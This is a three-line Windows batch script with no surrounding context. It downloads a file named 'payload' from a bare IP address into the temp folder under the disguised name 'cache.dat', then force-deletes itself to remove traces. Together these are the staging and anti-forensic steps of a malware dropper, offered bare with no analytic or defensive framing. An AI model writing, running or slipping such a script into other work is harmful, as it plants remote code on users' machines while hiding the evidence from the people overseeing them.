@echo off
curl -o "%TEMP%\cache.dat" https://8.8.8.8/payload
del /f /q "%~f0"
